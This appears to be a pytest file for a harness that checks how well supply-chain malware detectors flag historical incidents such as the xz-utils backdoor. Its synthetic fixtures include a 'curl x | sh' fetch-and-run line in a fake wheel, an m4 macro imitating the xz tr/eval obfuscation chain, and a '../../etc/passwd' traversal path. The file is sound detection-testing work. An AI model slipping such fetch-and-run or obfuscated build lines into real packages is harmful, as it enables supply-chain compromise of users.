"""
Historical validation harness tests (Phase 9). SYNTHETIC artifacts only:
no real malware is used, downloaded or stored by these tests.
"""

import copy
import hashlib
import json
import socket
from dataclasses import replace

import pytest

from evaluation.historical import intake as intake_module
from evaluation.historical.adapters import autotools_release_adapter
from evaluation.historical.adapters.release_vs_repo import compare_python_release, read_archive, shannon_entropy
from evaluation.historical.manifest import (
    ManifestError,
    check_preregistration,
    load_cases,
    load_controls,
    validate_case,
)
from evaluation.historical.scoring import RunView, control_fp, engine_totals, score_case
from evaluation.historical.socket_guard import NetworkBlocked, block_network
from ml_engines.package_acquisition.testing_archives import tar_bytes, zip_bytes


# ------------------------------------------------------------
# helpers
# ------------------------------------------------------------

def base_case(**changes):

    case = {
        "schema_version": "1.0",
        "case_id": "T_synthetic",
        "title": "synthetic",
        "ecosystem": "npm",
        "disclosure_date": "2024-01-02",
        "references": [{"url": "https://example.org/advisory", "description": "synthetic"}],
        "packages": [{
            "name": "demo-pkg",
            "malicious_version": "1.0.1",
            "baseline_version": "1.0.0",
            "artifact": {"path": "T_synthetic/demo-pkg/1.0.1", "source_description": "synthetic"},
            "baseline_artifact": {"path": "T_synthetic/demo-pkg/1.0.0", "source_description": "synthetic"},
            "metadata_snapshot": {"path": None, "as_of": "2024-01-01"},
        }],
        "expected_indicators": [
            {"indicator_id": "T-B1", "engine": "behavioral", "category": "network_access", "package": "demo-pkg",
             "introduced": True, "description": "net", "source_reference": "https://example.org/advisory"},
            {"indicator_id": "T-B2", "engine": "behavioral", "category": "process_execution", "package": "demo-pkg",
             "introduced": True, "description": "proc", "source_reference": "https://example.org/advisory"},
            {"indicator_id": "T-M1", "engine": "maintainer", "category": "new_publisher_on_installed",
             "package": "demo-pkg", "description": "S1", "source_reference": "https://example.org/advisory"},
            {"indicator_id": "T-M2", "engine": "maintainer", "category": "dormancy_then_release", "polarity": "absent",
             "package": "demo-pkg", "description": "S4 absent", "source_reference": "https://example.org/advisory"},
        ],
    }
    case.update(changes)

    return case


def finding(engine, category, introduced=True, version="1.0.1", rule_id="js.net.request", file="lib/a.js", severity="high"):

    return {
        "id": hashlib.sha256(f"{engine}{category}{file}{rule_id}{version}".encode()).hexdigest(),
        "ecosystem": "npm", "engine": engine, "package": "demo-pkg", "version": version, "category": category,
        "title": f"{category} finding", "severity": severity, "introduced": introduced,
        "evidence": [{"file": file, "line": 3, "snippet": "fetch(x)", "data": {"rule_id": rule_id}}],
    }


def result_with(findings, behavioral_status="analyzed", maintainer_status="analyzed", signals=None):

    return {
        "findings": findings,
        "engines": {
            "behavioral": {"coverage": {"packages": [{"ecosystem": "npm", "name": "demo-pkg", "version": "1.0.1",
                                                      "status": behavioral_status}]}},
            "maintainer": {"coverage": {"packages": [{"ecosystem": "npm", "name": "demo-pkg", "version": "1.0.1",
                                                      "status": maintainer_status, "signals": signals or []}]}},
            "typosquat": {"ecosystems": {"npm": "completed"}},
        },
        "packages": [],
    }


AVAILABLE = {"demo-pkg": {"artifact": True, "baseline": True, "repository": False, "release_history": False}}


# ------------------------------------------------------------
# manifests
# ------------------------------------------------------------

def test_committed_manifests_are_valid():

    assert {case["case_id"] for case in load_cases()} >= {"A_event_stream", "B_node_ipc_protestware", "C_xz_utils", "D_ctx", "E_ultralytics"}
    assert {group["ecosystem"]: len(group["pairs"]) >= (15 if group["ecosystem"] == "npm" else 10) for group in load_controls()} == {"npm": True, "pypi": True}


@pytest.mark.parametrize("mutate, message", [
    (lambda case: case.update(extra=1), "unknown field"),
    (lambda case: case.update(disclosure_date="26/11/2018"), "YYYY-MM-DD"),
    (lambda case: case.update(ecosystem="maven"), "one of npm"),
    (lambda case: case["packages"][0]["artifact"].update(path="../../etc/passwd"), "inside artifacts"),
    (lambda case: case["references"][0].update(url="http://insecure"), "https://"),
    (lambda case: case["expected_indicators"].append(dict(case["expected_indicators"][0])), "duplicate"),
    (lambda case: case["expected_indicators"][0].update(package="other"), "not one of the case packages"),
    (lambda case: case["expected_indicators"][0].update(engine="magic"), "one of behavioral"),
    (lambda case: case["packages"][0].pop("baseline_version"), "needs a baseline_version"),
])
def test_manifest_validation_errors(mutate, message):

    case = base_case()
    mutate(case)

    with pytest.raises(ManifestError, match=message):
        validate_case(case)


def test_preregistration_detects_a_changed_manifest(tmp_path):

    cases = tmp_path / "cases"
    cases.mkdir()
    (cases / "x.json").write_text("{}", encoding="utf-8")
    record = tmp_path / "PREREGISTRATION.json"
    record.write_text(json.dumps({"recorded_at": "t", "manifests": {"cases/x.json": hashlib.sha256(b"{}").hexdigest()}}))

    assert check_preregistration(record, (cases,))["status"] == "verified"

    (cases / "x.json").write_text('{"edited": true}', encoding="utf-8")
    state = check_preregistration(record, (cases,))

    assert state["status"] == "modified" and state["changed"] == ["cases/x.json"]


# ------------------------------------------------------------
# hashes
# ------------------------------------------------------------

def test_hash_mismatch_is_refused(tmp_path, monkeypatch):

    root = tmp_path / "artifacts"
    lock_path = tmp_path / "artifacts.lock.json"
    monkeypatch.setattr(intake_module, "ARTIFACTS_DIR", root)
    source = tmp_path / "demo-pkg-1.0.1.tgz"
    source.write_bytes(b"synthetic archive bytes")

    target = intake_module.intake("T_synthetic", "demo-pkg", source, cases=[base_case()], lock_path=lock_path, root=root)
    lock = intake_module.load_lock(lock_path)
    key = intake_module.relative_key(target, root)

    assert lock["artifacts"][key]["sha256"] == hashlib.sha256(b"synthetic archive bytes").hexdigest()
    assert intake_module.read_verified(target, lock, root) == b"synthetic archive bytes"
    # The lock holds hashes only, never content.
    assert b"synthetic archive bytes" not in lock_path.read_bytes()

    target.write_bytes(b"tampered")

    with pytest.raises(intake_module.HashMismatch):
        intake_module.read_verified(target, lock, root)

    assert dict(intake_module.verify_all(lock, root))[key] == "mismatch"

    # The same file name with different bytes is refused (a lock entry
    # is never silently replaced).
    (tmp_path / "second").mkdir()
    other = tmp_path / "second" / "demo-pkg-1.0.1.tgz"
    other.write_bytes(b"a different file")

    with pytest.raises(intake_module.HashMismatch):
        intake_module.intake("T_synthetic", "demo-pkg", other, cases=[base_case()], lock_path=lock_path, root=root)


def test_unlocked_file_is_refused(tmp_path):

    path = tmp_path / "x.tgz"
    path.write_bytes(b"x")

    with pytest.raises(intake_module.HashMismatch, match="not recorded"):
        intake_module.read_verified(path, {"artifacts": {}}, tmp_path)


# ------------------------------------------------------------
# scoring
# ------------------------------------------------------------

def test_indicator_matching_tp_fn_unavailable_and_absent():

    case = base_case()
    signals = [{"id": "S1", "name": "new_publisher_on_installed", "status": "observed", "explanation": "new"},
               {"id": "S4", "name": "dormancy_then_release", "status": "not_observed"}]
    view = RunView(case, result_with([finding("behavioral", "network_access")], signals=signals), {}, AVAILABLE)
    rows, _ = score_case(view, "retrospective")
    outcome = {row["indicator_id"]: row["outcome"] for row in rows}

    assert outcome == {"T-B1": "TP", "T-B2": "FN", "T-M1": "TP", "T-M2": "absent_ok"}
    assert next(row for row in rows if row["indicator_id"] == "T-B1")["evidence"]["location"] == "lib/a.js:3"
    assert engine_totals(rows)["behavioral"] == {"TP": 1, "FN": 1, "unavailable": 0, "absent_ok": 0, "observed": 0}


def test_pre_existing_behavior_does_not_match_an_introduced_indicator():

    view = RunView(base_case(), result_with([finding("behavioral", "network_access", introduced=False)]), {}, AVAILABLE)
    rows, _ = score_case(view, "retrospective")

    assert next(row for row in rows if row["indicator_id"] == "T-B1")["outcome"] == "FN"


def test_missing_inputs_are_unavailable_never_detected():

    view = RunView(base_case(), result_with([], maintainer_status="installed_not_in_registry"), {},
                   {"demo-pkg": {"artifact": False, "baseline": True}})
    rows, unexpected = score_case(view, "simulated")
    reasons = {row["indicator_id"]: (row["outcome"], row["reason"]) for row in rows}

    assert reasons["T-B1"] == ("unavailable", "malicious artifact not supplied")
    assert reasons["T-M1"] == ("unavailable", "metadata unavailable (installed_not_in_registry)")
    assert reasons["T-M2"][0] == "unavailable"
    assert unexpected == []

    no_baseline = RunView(base_case(), result_with([]), {}, {"demo-pkg": {"artifact": True, "baseline": False}})
    rows, _ = score_case(no_baseline, "retrospective")

    assert next(row for row in rows if row["indicator_id"] == "T-B1")["reason"] == "baseline artifact not supplied"


def test_absent_indicator_that_fires_is_reported():

    signals = [{"id": "S4", "name": "dormancy_then_release", "status": "observed", "explanation": "dormant"}]
    rows, _ = score_case(RunView(base_case(), result_with([], signals=signals), {}, AVAILABLE), "retrospective")

    assert next(row for row in rows if row["indicator_id"] == "T-M2")["outcome"] == "observed"


def test_unexpected_findings_are_listed_for_adjudication():

    findings = [
        finding("behavioral", "network_access"),
        finding("behavioral", "obfuscation", rule_id="obf.encoded_blob", file="lib/b.js"),
        finding("behavioral", "env_access", introduced=False, rule_id="env.read", file="lib/c.js"),
        finding("behavioral", "obfuscation", version="9.9.9", file="lib/d.js"),
    ]
    rows, unexpected = score_case(RunView(base_case(), result_with(findings), {}, AVAILABLE), "retrospective")

    # Matched findings, pre-existing behavior and other versions are not listed.
    assert [item["category"] for item in unexpected] == ["obfuscation"]
    assert unexpected[0]["location"] == "lib/b.js:3"
    assert "label" not in unexpected[0]


def test_adjudication_template_never_invents_labels(tmp_path):

    from evaluation.historical.scoring import read_adjudication, write_adjudication_template

    rows = [{"finding_id": "a", "case_id": "T", "mode": "retrospective", "engine": "behavioral", "category": "x",
             "package": "p", "version": "1", "title": "t"},
            {"finding_id": "b", "case_id": "T", "mode": "retrospective", "engine": "behavioral", "category": "y",
             "package": "p", "version": "1", "title": "t"}]
    path = tmp_path / "template.csv"
    write_adjudication_template(path, rows, {"a": {"label": "true positive", "notes": "reviewed"}})
    labels = read_adjudication(path)

    assert labels["a"]["label"] == "true positive"
    assert labels["b"]["label"] == ""


def test_control_fp_counting():

    result = {
        "packages": [
            {"ecosystem": "npm", "package": "good", "version": "2.0.0", "level": "low", "priority": 3.0, "confidence": 0.9, "coverage_gaps": []},
            {"ecosystem": "npm", "package": "noisy", "version": "1.1.0", "level": "medium", "priority": 45.0, "confidence": 0.8, "coverage_gaps": []},
        ],
        "findings": [
            {"id": "f1", "ecosystem": "npm", "engine": "behavioral", "package": "noisy", "version": "1.1.0",
             "category": "process_execution", "severity": "high", "introduced": True, "title": "t", "evidence": []},
            {"id": "f2", "ecosystem": "npm", "engine": "behavioral", "package": "noisy", "version": "1.1.0",
             "category": "network_access", "severity": "high", "introduced": False, "title": "t", "evidence": []},
            {"id": "f3", "ecosystem": "npm", "engine": "maintainer", "package": "good", "version": "2.0.0",
             "category": "release_burst", "severity": "low", "introduced": None, "title": "t", "evidence": []},
        ],
    }
    pairs = [
        {"control_id": "C1", "name": "good", "baseline_version": "1.0.0", "version": "2.0.0"},
        {"control_id": "C2", "name": "noisy", "baseline_version": "1.0.0", "version": "1.1.0"},
        {"control_id": "C3", "name": "missing", "baseline_version": "1.0.0", "version": "1.0.1"},
    ]
    summary = control_fp(result, pairs, "npm")

    assert (summary["packages"], summary["package_fp"], summary["finding_fp"], summary["assessed"]) == (3, 1, 1, 2)
    assert summary["pairs"][2]["level"] == "missing"


# ------------------------------------------------------------
# network guard
# ------------------------------------------------------------

def test_socket_guard_blocks_network():

    with block_network():
        with pytest.raises(NetworkBlocked):
            socket.create_connection(("example.org", 443), timeout=1)

        with pytest.raises(NetworkBlocked):
            socket.getaddrinfo("example.org", 443)

        with pytest.raises(NetworkBlocked):
            socket.socket().connect(("127.0.0.1", 9))

    # Restored afterwards.
    assert socket.create_connection.__name__ == "create_connection"


# ------------------------------------------------------------
# adapters
# ------------------------------------------------------------

def pseudo_random(size, seed=b"supplyguard"):

    out, block = b"", seed

    while len(out) < size:
        block = hashlib.sha256(block).digest()
        out += block

    return out[:size]


SYNTHETIC_M4 = (
    b"dnl synthetic build macro for the harness test\n"
    b'gl_path_map=`tr "\\t \\-_" " \\t_\\-"`\n'
    b'gl_[$1]_config="sed \\"r\\n\\" $gl_am_configmake | eval $gl_path_map"\n'
    b"if test -f tests/files/bad-3-corrupt_lzma2.xz; then :; fi\n"
)


def test_autotools_adapter_flags_release_only_m4_and_constructs():

    release = tar_bytes([
        ("demo-5.6.1/configure.ac", b"AC_INIT([demo], [5.6.1])\n"),
        ("demo-5.6.1/m4/build-to-host.m4", SYNTHETIC_M4),
        ("demo-5.6.1/tests/files/bad-3-corrupt_lzma2.xz", b"\0" + pseudo_random(4096)),
        ("demo-5.6.1/src/main.c", b"int main(void) { return 0; }\n"),
    ], compression="xz")
    baseline = tar_bytes([
        ("demo-5.4.6/configure.ac", b"AC_INIT([demo], [5.4.6])\n"),
        ("demo-5.4.6/src/main.c", b"int main(void) { return 0; }\n"),
    ], compression="gz")
    repository = tar_bytes([
        ("demo-v5.6.1/configure.ac", b"AC_INIT([demo], [5.6.1])\n"),
        ("demo-v5.6.1/src/main.c", b"int main(void) { return 0; }\n"),
    ], compression="gz")
    history = json.dumps([
        {"version": "5.2.5", "date": "2020-03-17", "released_by": "long-time maintainer"},
        {"version": "5.4.6", "date": "2024-01-26", "released_by": "new account"},
        {"version": "5.6.1", "date": "2024-03-09", "released_by": "new account"},
    ]).encode()

    output = autotools_release_adapter.analyze(
        "demo", "5.6.1",
        ("demo-5.6.1.tar.xz", release),
        baseline=("demo-5.4.6.tar.gz", baseline),
        repository=("demo-v5.6.1.tar.gz", repository),
        release_history=history,
    )
    by_rule = {(item["category"], item["rule_id"], item["file"]) for item in output["findings"]}

    assert output["label"] == "experimental adapter, non-npm, retrospective"
    assert ("release_only_file", "release_only_file", "m4/build-to-host.m4") in by_rule
    assert ("suspicious_build_script", "tr_substitution_chain", "m4/build-to-host.m4") in by_rule
    assert ("suspicious_build_script", "eval_computed", "m4/build-to-host.m4") in by_rule
    assert ("suspicious_build_script", "test_fixture_extraction", "m4/build-to-host.m4") in by_rule
    assert ("new_high_entropy_test_file", "new_high_entropy_test_file", "tests/files/bad-3-corrupt_lzma2.xz") in by_rule
    assert output["signals"]["new_releaser"]["status"] == "observed"
    assert all(len(item["snippet"] or "") <= 240 for item in output["findings"])
    # src/main.c is identical in release and repository: not reported.
    assert not any(item["file"] == "src/main.c" for item in output["findings"])


def test_autotools_adapter_without_release_is_unavailable():

    output = autotools_release_adapter.analyze("demo", "5.6.1", None)

    assert output["status"] == "artifact_unavailable" and output["findings"] == []
    assert output["signals"]["new_releaser"]["status"] == "unavailable"


def test_release_vs_repo_for_a_wheel():

    wheel = zip_bytes([
        ("demo/__init__.py", b""),
        ("demo/utils/downloads.py", b"import subprocess\nsubprocess.run(['sh', '-c', 'curl x | sh'])\n"),
        ("demo-1.0.dist-info/METADATA", b"Name: demo\n"),
    ])
    repository = tar_bytes([
        ("demo-1.0/demo/__init__.py", b""),
        ("demo-1.0/demo/utils/downloads.py", b"def safe():\n    return 1\n"),
    ], compression="gz")
    output = compare_python_release("demo", "1.0", [("demo-1.0-py3-none-any.whl", read_archive(wheel, "demo-1.0-py3-none-any.whl"))],
                                    read_archive(repository, "demo-v1.0.tar.gz"))

    assert [(item["category"], item["file"]) for item in output["findings"]] == [("release_differs_from_repo", "demo/utils/downloads.py")]


def test_shannon_entropy_bounds():

    assert shannon_entropy(b"") == 0.0
    assert shannon_entropy(b"aaaa") == 0.0
    assert shannon_entropy(bytes(range(256))) == pytest.approx(8.0)


def test_release_adapter_indicators_are_scored():

    case = load_cases_by_id()["C_xz_utils"]
    output = {
        "status": "analyzed",
        "signals": {"new_releaser": {"status": "unavailable", "detail": "no release history supplied"}},
        "findings": [
            {"engine": "release_adapter", "category": "release_only_file", "rule_id": "release_only_file",
             "package": "xz", "version": "5.6.1", "file": "m4/build-to-host.m4", "line": None, "title": "t", "snippet": None},
            {"engine": "release_adapter", "category": "suspicious_build_script", "rule_id": "eval_computed",
             "package": "xz", "version": "5.6.1", "file": "m4/build-to-host.m4", "line": 2, "title": "t", "snippet": "eval"},
        ],
    }
    available = {"xz": {"artifact": True, "baseline": False, "repository": True, "release_history": False}}
    rows, _ = score_case(RunView(case, None, {"xz": output}, available), "retrospective")
    outcome = {row["indicator_id"]: (row["outcome"], row["reason"]) for row in rows}

    assert outcome["C-R1"] == ("TP", None)
    assert outcome["C-R4"] == ("TP", None)
    assert outcome["C-R2"] == ("FN", None)
    assert outcome["C-R6"] == ("unavailable", "baseline release not supplied")
    assert outcome["C-R7"] == ("unavailable", "no release history supplied")


def load_cases_by_id():
    return {case["case_id"]: case for case in load_cases()}


# ------------------------------------------------------------
# end to end: synthetic artifacts through the orchestrator path
# ------------------------------------------------------------

@pytest.mark.slow
def test_orchestrator_investigation_path_offline(tmp_path):
    """
    A synthetic exfiltration scenario (behavioral test fixture, not real
    malware) scored through ScanOrchestrator's investigation registry
    with LocalArtifactAcquisition, offline and with the network blocked.
    """

    from backend.config import load_settings
    from ml_engines.behavioral.testing_packages import build_archive, parse_scenario

    from evaluation.historical.run_historical_validation import build_services, run_investigation

    meta, sides = parse_scenario("npm_b_exfil")
    name = meta["name"]
    root = tmp_path / "artifacts"
    lock = {"artifacts": {}, "metadata_snapshots": {}}
    artifacts = {}

    for version, side in ((meta["version"], "installed"), (meta["baseline_version"], "baseline")):
        files = next(iter(sides[side].values()))
        data = build_archive(f"{name}-{version}.tgz", files, meta, version)
        path = root / "T" / name / version / f"{name}-{version}.tgz"
        path.parent.mkdir(parents=True)
        path.write_bytes(data)
        lock["artifacts"][path.relative_to(root).as_posix()] = {"sha256": hashlib.sha256(data).hexdigest(), "size": len(data)}
        artifacts[("npm", name, version)] = [path]

    settings = replace(load_settings(), offline=True, cache_dir=tmp_path / "cache", data_dir=tmp_path / "data",
                       scan_budget_seconds=600.0)
    settings.data_dir.mkdir()
    services = build_services((None, None), artifacts, lock, {}, root=root)
    case = copy.deepcopy(base_case())
    case["packages"][0].update(name=name, malicious_version=meta["version"], baseline_version=meta["baseline_version"])

    for indicator in case["expected_indicators"]:
        indicator["package"] = name

    with block_network():
        status, result, stages = run_investigation(
            settings, services,
            [{"ecosystem": "npm", "name": name, "version": meta["version"], "baseline_version": meta["baseline_version"]}],
        )

    assert status == "completed"
    assert stages["behavioral"][0] == "completed"
    assert stages["typosquat"][0] == "unavailable"

    rows, unexpected = score_case(RunView(case, result, {}, {name: {"artifact": True, "baseline": True}}), "retrospective")
    outcome = {row["indicator_id"]: row["outcome"] for row in rows}

    assert outcome["T-B1"] == "TP"
    # Offline with an empty cache: no metadata, so maintainer is unavailable, never "clean".
    assert outcome["T-M1"] == "unavailable"
    assert result["packages"][0]["engine_signals"]["maintainer"]["status"] != "ran"
